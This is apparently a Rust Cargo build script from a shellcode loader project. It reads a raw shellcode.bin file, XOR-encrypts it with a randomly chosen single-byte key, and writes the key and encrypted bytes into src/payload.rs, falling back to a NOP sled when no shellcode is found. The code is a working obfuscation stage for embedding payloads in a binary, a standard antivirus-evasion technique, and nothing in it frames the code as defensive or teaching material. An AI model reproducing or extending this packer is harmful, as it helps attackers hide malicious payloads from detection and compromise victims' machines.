use std::fs;
use std::path::Path;
use std::time::{SystemTime, UNIX_EPOCH};

struct SimpleRng {
    state: u64,
}
impl SimpleRng {
    fn new(seed: u64) -> Self {
        SimpleRng { state: seed }
    }
    fn next_u8(&mut self) -> u8 {
        self.state = self.state.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
        (self.state >> 24) as u8
    }
}

fn main() {
    let shellcode_path = "shellcode.bin";
    let out_path = "src/payload.rs";

    let seed = SystemTime::now()
        .duration_since(UNIX_EPOCH)
        .unwrap()
        .as_secs();
    let mut rng = SimpleRng::new(seed);

    if !Path::new(shellcode_path).exists() {
        let dummy: Vec<u8> = vec![0x90; 512];
        let key: u8 = rng.next_u8();
        let encrypted: Vec<u8> = dummy.iter().map(|b| b ^ key).collect();
        write_output(out_path, key, &encrypted);
        println!("cargo:warning=No shellcode.bin found, using dummy NOP sled.");
        return;
    }

    let raw = fs::read(shellcode_path).expect("Failed to read shellcode.bin");
    let key: u8 = rng.next_u8();
    let encrypted: Vec<u8> = raw.iter().map(|b| b ^ key).collect();
    write_output(out_path, key, &encrypted);
    println!("cargo:rerun-if-changed={shellcode_path}");
}

fn write_output(path: &str, key: u8, encrypted: &[u8]) {
    let len = encrypted.len();
    let bytes = encrypted
        .iter()
        .map(|b| b.to_string())
        .collect::<Vec<_>>()
        .join(", ");
    let content = format!(
        "pub const KEY: u8 = {key};\npub const ENCRYPTED_SHELLCODE: [u8; {len}] = [{bytes}];\n"
    );
    fs::write(path, content).unwrap();
}
